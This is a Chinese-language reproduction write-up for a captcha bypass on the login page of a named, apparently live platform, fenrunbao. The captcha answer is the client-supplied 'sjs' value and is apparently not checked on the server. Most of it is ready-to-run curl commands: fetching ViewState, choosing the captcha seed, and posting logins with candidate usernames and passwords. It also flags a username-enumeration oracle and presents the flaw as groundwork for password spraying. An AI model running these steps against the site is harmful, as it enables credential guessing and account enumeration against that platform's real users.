# fenrunbao（ASP.NET WebForms）登录图形验证码可预测 —— code.aspx?sjs= 客户端明文种子

## 原理
登录页 JS `getsjs()` 在**客户端**随机生成 4 位数字写入隐藏域 `sjs`，验证码图片经
`code.aspx?sjs=<该数字>` 取回，图像内容就是这 4 位数字本身。攻击者无需 OCR 识别图片，
直接读表单里的 `sjs` 明文即知答案；页面 `err_()` 也只在客户端比较 captcha==sjs。
实测服务端对错误/空验证码同样放行到账号校验分支 —— 验证码对在线口令尝试零防护。

## 前置条件
- 目标为 fenrunbao 平台登录页（ASP.NET WebForms，`__VIEWSTATEGENERATOR=C2EE9ABB`，隐藏域 `__VIEWSTATE`/`sjs`）；
- 需直连目标 IP：平台代理出口对该站 TLS 握手失败时，用 `--noproxy '*'` + `--resolve <域名>:443:<IP>`。

## 复现步骤
1) GET 登录页，确认 sjs 机制：
```
curl -sk --noproxy '*' --resolve frb.fenrunbao.cn:443:<IP> "https://frb.fenrunbao.cn/" -o login.html
```
判据（页面源码特征）：
- `<form method="post" action="./" id="Form1">` + 隐藏域 `__VIEWSTATE`、`__VIEWSTATEGENERATOR` 值 `C2EE9ABB`、`<input name="sjs">`
- JS：`getsjs(){...document.getElementById("sjs").value=checknum; Img1.src="code.aspx?sjs="+sjs}`
- JS：`err_(){if(yzm.value!=yzmy.value) alert("请输入正确的验证码!!")}`（纯客户端比较）

2) 任取一个 4 位值 X 取验证码图，可选做 OCR 对照（证明图像内容==X）：
```
curl -sk --noproxy '*' --resolve frb.fenrunbao.cn:443:<IP> -b cj.txt \
  -o code.png "https://frb.fenrunbao.cn/code.aspx?sjs=7654"
# Content-Type: image/Gif, 2138B；ddddocr 识别 → 7654（实测 sjs=1234→1234、sjs=9021→9021，3/3 一致）
```

3) 用已知答案提交登录，对照验证验证码不构成防护：
```
curl -sk --noproxy '*' --resolve frb.fenrunbao.cn:443:<IP> -b cj.txt \
  --data-urlencode '__EVENTTARGET=Submit1' \
  --data-urlencode '__EVENTARGUMENT=' \
  --data-urlencode '__VIEWSTATE=<步骤1 GET 取得>' \
  --data-urlencode '__VIEWSTATEGENERATOR=C2EE9ABB' \
  --data-urlencode 'Name=<候选账号>' \
  --data-urlencode 'Pwd=<候选口令>' \
  --data-urlencode 'captcha=7654' \
  --data-urlencode 'sjs=7654' \
  "https://frb.fenrunbao.cn/"
```
判据：返回 `<script>alert('没有此帐号!!');window.location.href='login.aspx';</script>`
= 请求已通过验证码环节、进入账号校验分支。
再提交 `captcha=0000` 或 `captcha=`（空）→ 仍是同一分支、无「验证码错误」文案
= 服务端根本不校验验证码。

## 判据汇总
- `code.aspx?sjs=<X>` 图像 OCR 结果 == X（3/3）→ 答案可预测（种子客户端可控）；
- 错误/空验证码 POST 不被验证码分支拒绝 → 验证码防护面为零；
- 账号分支文案 `没有此帐号!!` 可兼作用户名枚举 oracle。

## 失败时的常见原因
- 平台代理出口对目标 TLS 握手失败 → 加 `--noproxy '*' --resolve <域名>:443:<IP>` 直连目标解析 IP；
- `__VIEWSTATE` 失效/未带同会话 Cookie（ASP.NET_SessionId）→ 同一 cookie jar 内先 GET 再立刻 POST；
- code.aspx 返回非 GIF 或 OCR 与 sjs 不一致 → 确认请求里的 sjs 参数值与提交的 captcha/sjs 一致，换一个值重取即可（种子由客户端指定，实测 1234/7654/9021 三个值均复现）。

## 影响
验证码形同虚设：攻击者脚本化「GET 取 ViewState → 填 sjs 明文 → POST」即可对登录口令做不受验证码约束的在线尝试；本条目单独不构成入侵（还需口令命中），故定级 low，但它是同平台口令喷洒/枚举打法的直接前置。
